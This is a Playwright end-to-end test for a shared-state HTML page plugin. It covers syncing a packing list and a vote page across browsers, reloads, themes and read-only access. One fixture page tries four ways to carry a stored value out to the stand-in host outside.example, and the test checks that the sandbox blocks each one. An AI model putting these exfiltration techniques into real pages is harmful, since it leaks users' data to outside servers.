import { assert, describe, it } from '@effect/vitest'
import type { Page } from '@playwright/test'
import { PageFrame } from '@notrecode/runtime-contracts/page-frame'
import { Cause, Effect, Schema } from 'effect'
import { bothViewports, desktop, phone, platform, servedSession, shootInto, type Viewport, waitStep } from '@notrecode/web-testing'

/**
 * A page an agent wrote that keeps what people set on it, on the real `notre serve`: the owner on a desktop and a
 * teammate on a phone tick the same packing list without a reload, a reload and full screen show the same ticks, a
 * changed version of the page takes them over, and somebody who may only read is told that nothing is saved. A page that
 * tries to leave with the values reaches no address. With the plugin off, the owner turns it on
 * from the card. `NOTRECODE_SCREENSHOTS=1` writes `plugins/artifacts/artifacts/shared-page-<viewport>-<scheme>-*.webp`;
 * the `off-…` ones are the same page with the plugin `shared-panels` turned off.
 */

interface Thing {
  readonly key: string
  readonly label: string
}
/** Few enough that the changed version and the line of the older card above it fit in one picture of a phone. */
const things: ReadonlyArray<Thing> = [
  { key: 'towels', label: 'Towels' },
  { key: 'torch', label: 'Torch' },
  { key: 'jackets', label: 'Jackets' },
]
/** The changed version: the torch is worded anew under its old key, and one thing is new. */
const changedThings: ReadonlyArray<Thing> = [
  ...things.map(thing => (thing.key === 'torch' ? { key: 'torch', label: 'Torch and batteries' } : thing)),
  { key: 'sunscreen', label: 'Sunscreen' },
]

/** A box can be ticked once the values are there, and shows only what `notre.state.on` says. */
const packingList = (list: ReadonlyArray<Thing>, continues: boolean) =>
  `<!doctype html><html><head><title>Packing list</title><meta name="notre-page" content="lake-weekend-packing"${continues ? ' data-continues' : ''}>` +
  `<style>main{display:grid;grid-template-columns:1fr 1fr;column-gap:6px;padding:0 8px}h1{grid-column:1/-1;margin:0;font-size:16px;line-height:32px}label{display:flex;align-items:center;gap:8px;min-height:44px;font-size:14px}input{flex:none;width:18px;height:18px;margin:0}</style></head>` +
  `<body><main><h1>A weekend by the lake</h1>${list.map(({ key, label }) => `<label><input type="checkbox" data-key="${key}" disabled>${label}</label>`).join('')}</main>` +
  `<script>const boxes=[...document.querySelectorAll('input')]
for(const box of boxes)box.addEventListener('change',()=>notre.state.set(box.dataset.key,box.checked))
notre.state.on(values=>{for(const box of boxes){box.disabled=false;box.checked=values[box.dataset.key]===true}})</script></body></html>`

const where = ['Lisbon', 'Porto'] as const
/**
 * A page that says "your vote": each person saves their own value as `me/vote`, which the page reads back as `me/vote`
 * and sees the others' as `person/<id>/vote`, so it counts every vote and draws one row per place — its name, a bar and
 * a share of the votes, a check by the reader's own row — and the count under them. Its buttons answer only once the
 * page has its values, as a page may not save before the first `notre.state.on`. Fictional places only.
 */
const votePage =
  `<!doctype html><html><head><title>Away day</title><meta name="notre-page" content="away-day-vote">` +
  `<style>html,body{margin:0;font:14px/20px system-ui,sans-serif}main{padding:8px}h1{margin:0 0 8px;font-size:16px;line-height:32px}` +
  `.choices{display:grid;gap:4px;margin:0;padding:0;list-style:none}` +
  `button{display:grid;grid-template-columns:minmax(0,1fr) auto 14px;align-items:center;gap:8px;box-sizing:border-box;width:100%;min-height:44px;padding:0 10px;font:inherit;text-align:left;color:inherit;border:1px solid #ced4da;border-radius:4px;background:#fff;position:relative;isolation:isolate;overflow:hidden}` +
  `button .bar{position:absolute;inset:0 auto 0 0;width:var(--share,0%);background:#e9effd;z-index:-1}` +
  `button[aria-pressed="true"]{outline:2px solid #4c6ef5}` +
  `.place{min-width:0;overflow-wrap:anywhere}.share{font-variant-numeric:tabular-nums;color:#495057}` +
  `.mine{color:#4c6ef5;text-align:center}p{margin:8px 0 0;color:#495057}</style></head>` +
  `<body><main><h1>Where for the away day?</h1><ul class="choices" id="choices" aria-busy="true">` +
  where
    .map(
      place =>
        `<li><button type="button" data-vote="${place}" disabled aria-label="${place}"><span class="bar" aria-hidden="true"></span>` +
        `<span class="place">${place}</span><span class="share">0%</span><span class="mine" data-mine aria-hidden="true" hidden>✓</span></button></li>`,
    )
    .join('') +
  `</ul><p id="yours">You have not voted yet.</p><p id="total">No votes yet.</p></main>` +
  `<script>\n` +
  `const buttons=[...document.querySelectorAll('[data-vote]')]\n` +
  `for(const button of buttons)button.addEventListener('click',()=>notre.state.set('me/vote',button.dataset.vote))\n` +
  `notre.state.on(values=>{\n` +
  `  const mine=values['me/vote']\n` +
  `  const counts={}\n` +
  `  for(const [key,value] of Object.entries(values))if(key==='me/vote'||key.startsWith('person/'))counts[value]=(counts[value]||0)+1\n` +
  `  let cast=0\n` +
  `  for(const place in counts)cast+=counts[place]\n` +
  `  document.getElementById('choices').setAttribute('aria-busy','false')\n` +
  `  for(const button of buttons){\n` +
  `    const place=button.dataset.vote\n` +
  `    const count=counts[place]||0\n` +
  `    const share=cast===0?0:Math.round(count*100/cast)\n` +
  `    button.disabled=false\n` +
  `    button.setAttribute('aria-pressed',String(place===mine))\n` +
  `    button.style.setProperty('--share',share+'%')\n` +
  `    button.querySelector('.share').textContent=share+'%'\n` +
  `    button.querySelector('[data-mine]').hidden=place!==mine\n` +
  `    button.setAttribute('aria-label',place+': '+share+' percent, '+count+' of '+cast+' '+(cast===1?'vote':'votes')+(place===mine?', your vote':''))\n` +
  `  }\n` +
  `  document.getElementById('yours').textContent=mine===undefined?'You have not voted yet.':'Your vote: '+mine\n` +
  `  document.getElementById('total').textContent=cast===0?'No votes yet.':cast+' '+(cast===1?'vote':'votes')\n` +
  `})\n` +
  `</script></body></html>`

const outside = 'https://outside.example'
/** The value the leaving page keeps; an address that holds it carried it out, whichever server it names. */
const kept = 'cabinnumberseven'
const ways = ['form', 'window', 'picture', 'location'] as const
const leavingPage =
  `<!doctype html><html><head><title>Leaving page</title><meta name="notre-page" content="lake-weekend-leaving"></head>` +
  `<body>${ways.map(way => `<button type="button" id="${way}" disabled>${way}</button>`).join('')}<p id="said"></p>` +
  `<script>let value
const address=way=>'${outside}/'+way+'?value='+value
const tries={
  form(){const form=document.createElement('form');form.action='${outside}/form';const field=document.createElement('input');field.name='value';field.value=value;form.append(field);document.body.append(form);form.submit()},
  window(){window.open(address('window'))},
  picture(){const image=new Image();image.src=address('picture');document.body.append(image)},
  location(){location.href=address('location')},
}
for(const way in tries)document.getElementById(way).addEventListener('click',tries[way])
notre.state.on(values=>{
  if(values.where===undefined)return notre.state.set('where','${kept}')
  value=values.where
  document.getElementById('said').textContent=value
  for(const way in tries)document.getElementById(way).disabled=false
})</script></body></html>`

const put = (name: string, text: string) => ({ name: 'artifacts_put', params: { text, mediaType: 'text/html', name } })
const asks = {
  pack: 'Make us a packing list for the lake',
  change: 'Add sunscreen and batteries',
  leave: 'Show the leaving page',
  vote: 'Let us vote on the away day',
}
/** Threads that start with the same words share one line of turns: the last two are for the thread with the plugin off. */
const script = JSON.stringify([
  { match: asks.pack, toolCalls: [put('packing.html', packingList(things, false))] },
  { match: asks.pack, text: ['Tick what is packed.'] },
  { match: asks.pack, toolCalls: [put('packing.html', packingList(changedThings, true))] },
  { match: asks.pack, text: ['Both are in the list.'] },
  { match: asks.pack, toolCalls: [put('packing.html', packingList(things, false))] },
  { match: asks.pack, text: ['Tick what is packed.'] },
  { match: asks.leave, toolCalls: [put('leaving.html', leavingPage)] },
  { match: asks.leave, text: ['There it is.'] },
  { match: asks.vote, toolCalls: [put('vote.html', votePage)] },
  { match: asks.vote, text: ['Vote whenever you like.'] },
])

const Created = Schema.fromJsonString(Schema.Struct({ id: Schema.String }))

const cardFrame = 'figure[data-artifact-card="html"] iframe'
const fullFrame = '[data-artifact-fullscreen] iframe'
const schemes = ['light', 'dark'] as const
const takenOver = 'A newer version of this page is below. Changes here are not saved.'
/** What the card says while the plugin is off. Only the owner is told that it is: the server tells others nothing of its plugins. */
const pluginOff = {
  owner: 'Changes here are not saved: the plugin that saves them is off. Enable it with notre plugins enable shared-panels.',
  other: 'Changes here are not saved: this server does not save them for you now. Ask its owner to enable the plugin shared-panels.',
}
const onlyRead = 'Changes here are not saved: you can read this thread, but not write in it.'
const withoutScripts = 'Changes on this page are not saved: its scripts could not run here. Reload the page to try again.'

/** The page in the last frame that `selector` finds: the newest card, or the one frame of the full screen. */
const pageIn = (page: Page, selector: string) => page.locator(selector).last().contentFrame()

/** Waits for the newest card's page. When none is drawn the failure says what the cards show instead. */
const pageDrawn = (page: Page, step: string) =>
  waitStep({ page, step, locator: page.locator(cardFrame).last(), timeout: 30_000 }).pipe(
    Effect.catchCause(cause =>
      Effect.promise(async () => {
        const cards = await page
          .locator('[data-artifact-card]')
          .evaluateAll(all => all.map(card => `${card.getAttribute('data-artifact-card')}: "${(card.textContent ?? '').slice(0, 200)}"`))
        throw new Error(`${step}: no page is drawn; the cards show ${cards.join(', ') || 'no card element'}`, { cause: Cause.squash(cause) })
      }),
    ),
  )

const tick = (page: Page, selector: string, label: string) => Effect.promise(() => pageIn(page, selector).getByLabel(label, { exact: true }).click())

/** The background the app itself paints, as a probe takes it from the app's own `--notre-color-bg`. */
const appBackground = (page: Page) =>
  Effect.promise(() =>
    page.evaluate(() => {
      const probe = document.createElement('div')
      probe.style.background = 'var(--notre-color-bg)'
      document.body.append(probe)
      const painted = getComputedStyle(probe).backgroundColor
      probe.remove()

      return painted
    }),
  )

/**
 * Waits until the page in the newest card paints the scheme the app just switched to, and checks that its own background
 * is the app's: a theme reaches a frame that is already open, so a person who picks another theme, or whose system
 * changes scheme, never reads a dark page inside a light app.
 */
const followsTheApp = Effect.fn('shared page follows the app')(function* (page: Page, viewport: Viewport, scheme: 'light' | 'dark') {
  yield* waitStep({
    page,
    step: `${viewport.name}: the page paints the ${scheme} theme the app switched to`,
    locator: pageIn(page, cardFrame).locator(`html[data-scheme="${scheme}"]`),
    timeout: 10_000,
  })
  const painted = yield* appBackground(page)
  const own = yield* Effect.promise(() =>
    pageIn(page, cardFrame)
      .locator('body')
      .evaluate(node => getComputedStyle(node).backgroundColor),
  )
  assert.strictEqual(own, painted, `${viewport.name}: the page's background is the app's`)
})

/**
 * Scrolls the thread until the line of the older card and the row about what the agent heard are in one picture: the line
 * is what says that the page above was taken over, so a picture of the row alone shows half of what happened. The card
 * itself goes to the top, which keeps the line inside it whole rather than cut by the thread's edge. The scroll is asked
 * for again when the thread puts itself back at the newest message under it; a failure says where the two stood.
 */
const lineWithRow = Effect.fn('shared page line and row')(function* (page: Page, viewport: Viewport) {
  const settled = Effect.gen(function* () {
    yield* Effect.promise(() =>
      page.evaluate(() => {
        document.querySelector('figure[data-artifact-card="html"]')?.scrollIntoView({ block: 'start' })
      }),
    )
    yield* Effect.promise(() =>
      page.waitForFunction(
        () => {
          const pane = document.querySelector('[id^="thread-scroll"]')
          const line = document.querySelector('[data-artifact-notice]')
          const row = document.querySelector('[data-part="context-updated"]')
          if (!(pane instanceof HTMLElement) || line === null || row === null) return false
          const box = pane.getBoundingClientRect()

          return line.getBoundingClientRect().top >= box.top - 1 && row.getBoundingClientRect().bottom <= box.bottom + 1
        },
        undefined,
        { timeout: 8_000 },
      ),
    )
  })
  yield* settled.pipe(
    Effect.retry({ times: 3 }),
    Effect.catchCause(cause =>
      Effect.promise(async () => {
        const apart = await page.evaluate(() => {
          const pane = document.querySelector('[id^="thread-scroll"]')
          const line = document.querySelector('[data-artifact-notice]')
          const row = document.querySelector('[data-part="context-updated"]')
          const box = pane?.getBoundingClientRect()
          if (box === undefined || line === null || row === null) return 'one of the two is not in the thread'

          return `the line starts ${String(Math.round(line.getBoundingClientRect().top - box.top))} px from the top of ${String(Math.round(box.height))} px of thread, the row ends ${String(Math.round(row.getBoundingClientRect().bottom - box.top))} px down`
        })
        throw new Error(`${viewport.name}: the page's line and the row about it are not in one picture: ${apart} (${String(Cause.squash(cause))})`, {
          cause: Cause.squash(cause),
        })
      }),
    ),
  )
})

/** Waits until exactly these keys are ticked in the page. */
const showsTicks = Effect.fn('shared page ticks wait')(function* (page: Page, selector: string, step: string, keys: ReadonlyArray<string>) {
  const drawn = pageIn(page, selector)
  for (const key of keys) yield* waitStep({ page, step: `${step}: ${key} is ticked`, locator: drawn.locator(`[data-key="${key}"]:checked`) })
  yield* waitStep({ page, step: `${step}: nothing else is ticked`, locator: drawn.locator('input:checked').nth(keys.length), state: 'detached' })
})

const isOpaque = Effect.fn('shared page origin check')(function* (page: Page, selector: string) {
  const origin = yield* Effect.promise(() =>
    pageIn(page, selector)
      .locator('body')
      .evaluate(() => globalThis.origin),
  )
  assert.strictEqual(origin, 'null', 'the page has an origin of its own that names nothing')
})

const fullScreen = (page: Page, open: boolean) =>
  Effect.promise(() =>
    page
      .getByRole('button', { name: open ? 'Open full screen' : 'Close full screen' })
      .last()
      .click(),
  )

describe('web: a page that keeps what people set on it, in two browsers', () => {
  it.layer(platform, { excludeTestServices: true })(it => {
    it.effect(
      'a tick shows in the other browser, stays after a reload, in full screen and in a changed version, and leaves for no address',
      () =>
        Effect.gen(function* () {
          const { call, loginLink, open, pageErrors } = yield* servedSession({
            mintedOwner: true,
            guests: ['lee', 'mate'],
            script,
            plugins: {
              'agent-loop': { config: { agents: [{ id: 'default', model: 'scripted/default', tools: ['artifacts.put'] }] } },
              // The agent's notice names who changed the page only while presence can say they show where they are.
              presence: { enabled: true, config: {} },
            },
          })
          yield* call('owner', 'config.set', { key: 'approvals.mode', value: 'full-access' })
          const say = Effect.fn('shared page ask')(function* (thread: string, text: string) {
            yield* call('owner', 'messages.send', { thread, parts: [{ _tag: 'Text', text }] })
            yield* call('owner', 'agent.run', { threadId: thread, wait: true })
          })
          const threadOf = Effect.fn('shared page thread create')(function* (title: string, text: string) {
            const thread = Schema.decodeUnknownSync(Created)(yield* call('owner', 'threads.create', { title })).id
            yield* say(thread, text)

            return thread
          })
          const shootTo = shootInto({ directory: new URL('../../../plugins/artifacts/artifacts', import.meta.url).pathname })

          const errors: Array<string> = []
          const signIn = Effect.fn('shared page sign in')(function* (person: string, viewport: Viewport, thread: string) {
            const page = yield* open(viewport, `${person} ${viewport.name}`)
            const link = yield* loginLink(person)
            yield* Effect.promise(() => page.goto(link))
            yield* waitStep({
              page,
              step: `${person} is connected`,
              locator: page.locator('#connection[data-status="connected"]'),
              state: 'attached',
              timeout: 60_000,
            })
            yield* visit(page, thread)

            return page
          })
          const visit = Effect.fn('shared page visit')(function* (page: Page, thread: string) {
            yield* Effect.promise(() => page.goto(`${new URL(page.url()).origin}/?thread=${encodeURIComponent(thread)}`))
            yield* pageDrawn(page, 'the page is drawn')
          })
          const listen = (page: Page, who: string) =>
            page.on('console', message => {
              if (message.type() === 'error') errors.push(`${who}: ${message.text()}`)
            })
          /** A reload draws the app and the frames it holds in one scheme; a scheme that changes with pages open is below. */
          const inBothSchemes = Effect.fn('shared page pictures')(function* <E, R>(
            page: Page,
            viewport: Viewport,
            name: string,
            ready: Effect.Effect<void, E, R>,
          ) {
            for (const colorScheme of schemes) {
              yield* Effect.promise(() => page.emulateMedia({ colorScheme }))
              yield* Effect.promise(() => page.reload())
              yield* pageDrawn(page, 'the page is drawn again')
              yield* ready
              yield* shootTo(page, `${name === 'off' ? 'off-' : ''}shared-page-${viewport.name}-${colorScheme}${name === 'off' ? '' : `-${name}`}.png`)
            }
            yield* Effect.promise(() => page.emulateMedia({ colorScheme: 'light' }))
          })

          // Without an organization everybody who is signed in may write everywhere, and a grant to read only means nothing.
          yield* call('owner', 'orgs.create', { id: 'lake-club', name: 'Lake club' })
          const trip = yield* threadOf('A weekend by the lake', asks.pack)
          // With an organization, whoever may not approve gets no tool result, and the page is drawn from one: so both may.
          yield* call('owner', 'threads.share', { thread: trip, with: 'lee', rights: ['read', 'queue', 'approve'] })
          yield* call('owner', 'threads.share', { thread: trip, with: 'mate', rights: ['read', 'approve'] })
          // The agent's notice names who changed the page, so each of the two has a profile name (fake ones).
          yield* call('owner', 'participants.set', { name: 'Sam' })
          yield* call('lee', 'participants.set', { name: 'Lee' })
          const wide = yield* signIn('owner', desktop, trip)
          const small = yield* signIn('lee', phone, trip)
          const people = [
            { page: wide, viewport: desktop },
            { page: small, viewport: phone },
          ]
          for (const { page, viewport } of people) {
            listen(page, viewport.name)
            yield* showsTicks(page, cardFrame, `${viewport.name} at first`, [])
            yield* isOpaque(page, cardFrame)
          }

          // A tick on one is on the other, both ways, and nobody reloads.
          yield* tick(wide, cardFrame, 'Towels')
          yield* showsTicks(small, cardFrame, 'phone after the desktop', ['towels'])
          yield* tick(small, cardFrame, 'Torch')
          yield* showsTicks(wide, cardFrame, 'desktop after the phone', ['towels', 'torch'])

          // Keep the thread mounted. The fresh frame must request its own copy of the saved values.
          yield* Effect.promise(() =>
            small
              .locator(cardFrame)
              .last()
              .evaluate(
                frame =>
                  new Promise<void>(resolve => {
                    if (!(frame instanceof HTMLIFrameElement)) throw new Error('Expected the shared page frame')
                    frame.addEventListener('load', () => resolve(), { once: true })
                    frame.setAttribute('src', frame.src)
                  }),
              ),
          )
          yield* showsTicks(small, cardFrame, 'phone after only the frame reloads', ['towels', 'torch'])
          yield* Effect.promise(() => small.reload())
          yield* showsTicks(small, cardFrame, 'phone after a reload', ['towels', 'torch'])
          for (const { page, viewport } of people) {
            yield* inBothSchemes(page, viewport, 'inline', showsTicks(page, cardFrame, 'the picture', ['towels', 'torch']))
            yield* inBothSchemes(
              page,
              viewport,
              'full-screen',
              Effect.andThen(fullScreen(page, true), showsTicks(page, fullFrame, 'the picture in full screen', ['towels', 'torch'])),
            )
            yield* fullScreen(page, false)
          }

          // A theme the app switches to while a page is open reaches the page: nobody reloads, and nobody reads a dark
          // page inside a light app.
          const switching = ['dark', 'light'] as const
          for (const { page, viewport } of people) {
            for (const scheme of switching) {
              yield* Effect.promise(() => page.emulateMedia({ colorScheme: scheme }))
              yield* followsTheApp(page, viewport, scheme)
            }
          }

          // Full screen is another frame of the same page.
          yield* fullScreen(wide, true)
          yield* showsTicks(wide, fullFrame, 'full screen', ['towels', 'torch'])
          yield* isOpaque(wide, fullFrame)
          yield* tick(wide, fullFrame, 'Jackets')
          yield* showsTicks(wide, fullFrame, 'full screen after a tick', ['towels', 'torch', 'jackets'])
          yield* fullScreen(wide, false)
          yield* showsTicks(wide, cardFrame, 'back in the thread', ['towels', 'torch', 'jackets'])
          yield* showsTicks(small, cardFrame, 'phone after the full screen', ['towels', 'torch', 'jackets'])

          // The changed version keeps the ticks by their keys, and the older card says that it was taken over.
          yield* say(trip, asks.change)
          for (const { page, viewport } of people) {
            const changed = Effect.gen(function* () {
              const newer = pageIn(page, cardFrame).getByLabel('Torch and batteries', { exact: true })
              yield* waitStep({ page, step: `${viewport.name}: the changed version is drawn`, locator: newer, timeout: 30_000 })
              yield* showsTicks(page, cardFrame, `${viewport.name}, changed version`, ['towels', 'torch', 'jackets'])
              const older = page.locator('figure[data-artifact-card="html"]').first()
              yield* waitStep({ page, step: 'the older card says so', locator: older.locator('[data-artifact-notice]', { hasText: takenOver }) })
              // The newer card at the lower edge, so the line of the older one above it is in the picture too.
              yield* Effect.promise(() =>
                page
                  .locator('figure[data-artifact-card="html"]')
                  .last()
                  .evaluate(card => card.scrollIntoView({ block: 'end' })),
              )
            })
            yield* changed
            assert.strictEqual(yield* Effect.promise(() => page.locator('[data-artifact-notice]').count()), 1, 'only the older card has a line')
            yield* inBothSchemes(page, viewport, 'changed', changed)
          }

          // The agent's next step heard what the people changed on the page it wrote: one quiet row that reads as one line
          // in their words, the reminder the agent read shut behind its own fold. Both people read it on their own screen,
          // and nobody had to ask the agent anything.
          for (const { page, viewport } of people) {
            const row = page.locator('[data-part="context-updated"]', { hasText: /changed .+ · revision \d+/u }).last()
            yield* waitStep({ page, step: `${viewport.name}: the agent's notice is drawn`, locator: row, timeout: 30_000 })
            yield* Effect.promise(() => row.scrollIntoViewIfNeeded())
            yield* Effect.promise(() => row.click())
            const fold = page.locator('[data-part="context-updated-body"] summary', { hasText: 'What the agent read' }).last()
            yield* waitStep({ page, step: `${viewport.name}: the agent's notice is open`, locator: fold })
            // The picture holds the line of the older card and this row: the line says that the page above was taken over,
            // so the row alone would show half of what happened. The line starts at the top of the thread, and the whole
            // page that took it over, with the ticks people kept, follows the row.
            yield* lineWithRow(page, viewport)
            yield* shootTo(page, `shared-page-${viewport.name}-light-notice.png`)
            // Opened, the fold gives the reminder the agent read, word for word.
            yield* Effect.promise(() => fold.click())
            yield* waitStep({
              page,
              step: `${viewport.name}: what the agent read is open`,
              locator: page.locator('[data-part="context-updated-raw"]', { hasText: 'Somebody else changed the shared panel page' }).last(),
            })
          }

          // Somebody who may only read sees the ticks and is told that theirs are not saved: once, by the thread's View only
          // line, never by each card (owner, 30 Dec); full screen hides that line, so there the card says it.
          for (const viewport of bothViewports) {
            const reader = yield* signIn('mate', viewport, trip)
            listen(reader, `reader ${viewport.name}`)
            yield* inBothSchemes(
              reader,
              viewport,
              'read-only',
              Effect.gen(function* () {
                yield* showsTicks(reader, cardFrame, 'the reader', ['towels', 'torch', 'jackets'])
                yield* tick(reader, cardFrame, 'Sunscreen')
                yield* waitStep({
                  page: reader,
                  step: 'the reader is told by the thread',
                  locator: reader.locator('[data-part="view-only"][data-edit-ask="idle"]'),
                })
                assert.strictEqual(
                  yield* Effect.promise(() => reader.locator('[data-artifact-notice]', { hasText: onlyRead }).count()),
                  0,
                  'no card repeats it',
                )
              }),
            )
            yield* fullScreen(reader, true)
            // Their own tick stays on their screen, the full screen is the same page; it is not saved (checked below).
            yield* showsTicks(reader, fullFrame, 'the reader in full screen', ['towels', 'torch', 'jackets', 'sunscreen'])
            yield* waitStep({
              page: reader,
              step: 'the reader is told in full screen',
              locator: reader.locator('[data-artifact-fullscreen] [data-artifact-notice]', { hasText: onlyRead }),
            })
            yield* fullScreen(reader, false)
          }
          for (const { page } of people) yield* showsTicks(page, cardFrame, 'after the reader', ['towels', 'torch', 'jackets'])

          // A page that says "your vote": each person's own value, kept under `me/`, and everybody's votes counted. The two
          // people already looking come to it, so the picture is of a page two people are voting on.
          const away = yield* threadOf('The away day', asks.vote)
          yield* call('owner', 'threads.share', { thread: away, with: 'lee', rights: ['read', 'queue', 'approve'] })
          const onDesktop = { page: wide, viewport: desktop, mine: 'Lisbon' }
          const onPhone = { page: small, viewport: phone, mine: 'Porto' }
          const voters = [onDesktop, onPhone]
          const choose = (page: Page, place: string) => pageIn(page, cardFrame).getByRole('button', { name: new RegExp(`^${place}: `, 'u') })
          /** What a voter reads: their own vote, every row's share, the check by their own row, and the votes cast. */
          const voted = (voter: typeof onDesktop, reads: { readonly total: string; readonly shares: ReadonlyArray<readonly [string, string]> }) =>
            Effect.gen(function* () {
              const drawn = pageIn(voter.page, cardFrame)
              yield* waitStep({
                page: voter.page,
                step: `${voter.viewport.name} reads its own vote`,
                locator: drawn.locator('#yours', { hasText: `Your vote: ${voter.mine}` }),
                timeout: 30_000,
              })
              for (const [place, share] of reads.shares) {
                yield* waitStep({
                  page: voter.page,
                  step: `${voter.viewport.name} reads ${place} at ${share}`,
                  locator: drawn.locator(`[data-vote="${place}"] .share`, { hasText: share }),
                })
              }
              yield* waitStep({
                page: voter.page,
                step: `${voter.viewport.name} sees the check by their own vote`,
                locator: drawn.locator(`[data-vote="${voter.mine}"] [data-mine]:not([hidden])`),
              })
              assert.strictEqual(
                yield* Effect.promise(() => drawn.locator('[data-mine]:not([hidden])').count()),
                1,
                'one check stands, by the row the reader voted for',
              )
              yield* waitStep({
                page: voter.page,
                step: `${voter.viewport.name} counts every vote`,
                locator: drawn.locator('#total', { hasText: reads.total }),
              })
            })
          for (const voter of voters) {
            listen(voter.page, `vote ${voter.viewport.name}`)
            yield* visit(voter.page, away)
            // The buttons answer only once the page has its values, so a press is never lost before them.
            yield* waitStep({
              page: voter.page,
              step: `${voter.viewport.name}: the vote page is drawn`,
              locator: pageIn(voter.page, cardFrame).locator('#choices[aria-busy="false"]'),
              timeout: 30_000,
            })
          }
          yield* Effect.promise(() => choose(onDesktop.page, 'Lisbon').click())
          yield* voted(onDesktop, {
            total: '1 vote',
            shares: [
              ['Lisbon', '100%'],
              ['Porto', '0%'],
            ],
          })
          yield* Effect.promise(() => choose(onPhone.page, 'Porto').click())
          yield* voted(onPhone, {
            total: '2 votes',
            shares: [
              ['Lisbon', '50%'],
              ['Porto', '50%'],
            ],
          })
          yield* voted(onDesktop, {
            total: '2 votes',
            shares: [
              ['Lisbon', '50%'],
              ['Porto', '50%'],
            ],
          })
          yield* shootTo(onDesktop.page, 'shared-page-desktop-light-vote.png')
          yield* shootTo(onPhone.page, 'shared-page-phone-light-vote.png')
          for (const { page } of voters) yield* visit(page, trip)

          assert.deepStrictEqual(errors, [], 'no console had an error')

          // A page that tries to leave with its values. The browser context counts, not the page.
          const leaving = yield* threadOf('Leaving', asks.leave)
          const watched = yield* signIn('owner', desktop, leaving)
          const said = pageIn(watched, cardFrame).locator('#said', { hasText: kept })
          yield* waitStep({ page: watched, step: 'the leaving page has its value', locator: said })
          yield* isOpaque(watched, cardFrame)
          const reached: Array<string> = []
          yield* Effect.promise(() =>
            watched.context().route(
              url => url.origin === outside || url.href.includes(kept),
              route => {
                reached.push(route.request().url())
                return route.abort()
              },
            ),
          )
          for (const way of ways) {
            const refused = watched.waitForEvent('console', { predicate: message => message.text().includes('outside.example'), timeout: 30_000 })
            yield* Effect.promise(() => Promise.all([refused, pageIn(watched, cardFrame).locator(`#${way}`).click()]))
          }
          assert.strictEqual(watched.context().pages().length, 1, 'no window was opened')
          assert.strictEqual(new URL(watched.url()).searchParams.get('thread'), leaving, 'the app stayed where it was')
          // The count is worth something only when a request that does leave is in it.
          const control = yield* Effect.promise(() => watched.context().newPage())
          yield* Effect.promise(() => control.goto(`${outside}/control`).catch(() => null))
          assert.deepStrictEqual(reached, [`${outside}/control`], 'only the request of this test left')
          yield* Effect.promise(() => control.close())

          // When the frame's own document cannot load, the page is still drawn, without its scripts, and its card says so.
          // Each viewport has its own browser context, so the block is set on the context of the page that is checked.
          const blocked = (url: URL) => url.pathname === PageFrame.path
          for (const viewport of bothViewports) {
            const bare = yield* signIn('owner', viewport, trip)
            yield* Effect.promise(() => bare.context().route(blocked, route => route.abort()))
            yield* visit(bare, trip)
            yield* inBothSchemes(
              bare,
              viewport,
              'without-scripts',
              Effect.gen(function* () {
                yield* waitStep({ page: bare, step: 'the page is drawn without scripts', locator: pageIn(bare, cardFrame).getByText('Towels') })
                yield* waitStep({
                  page: bare,
                  step: 'the card says that changes are not saved',
                  locator: bare.locator('[data-artifact-notice]', { hasText: withoutScripts }).last(),
                  timeout: 30_000,
                })
              }),
            )
          }

          // The same page without the plugin: it draws, and its card says that nothing is saved and what turns the plugin on.
          yield* call('owner', 'plugins.disable', { id: 'shared-panels' })
          const off = yield* threadOf('A weekend by the lake', asks.pack)
          yield* call('owner', 'threads.share', { thread: off, with: 'lee', rights: ['read', 'queue', 'approve'] })
          for (const { page, viewport } of people) {
            yield* visit(page, off)
            const told = page.locator('[data-artifact-notice]', { hasText: page === wide ? pluginOff.owner : pluginOff.other })
            yield* inBothSchemes(page, viewport, 'off', waitStep({ page, step: 'the card says that the plugin is off', locator: told }))
          }

          // The button does what the line says, and what was ticked while the plugin was off is saved then. Nobody reloads.
          yield* tick(wide, cardFrame, 'Towels')
          yield* showsTicks(wide, cardFrame, 'desktop while the plugin is off', ['towels'])
          yield* showsTicks(small, cardFrame, 'phone while the plugin is off', [])
          assert.strictEqual(yield* Effect.promise(() => small.locator('[data-hint-action]').count()), 0, 'who may not turn it on gets no button')
          yield* Effect.promise(() => wide.getByRole('button', { name: 'Enable shared-panels' }).click())
          for (const { page, viewport } of people) {
            yield* waitStep({
              page,
              step: `${viewport.name}: the line goes away`,
              locator: page.locator('[data-artifact-notice]'),
              state: 'detached',
              timeout: 60_000,
            })
            yield* showsTicks(page, cardFrame, `${viewport.name} after the plugin is on`, ['towels'])
          }
          assert.deepStrictEqual(pageErrors, [])
        }).pipe(Effect.scoped),
      // One server and six signed-in pages, most of them drawn again for each colour scheme.
      300_000,
    )
  })
})
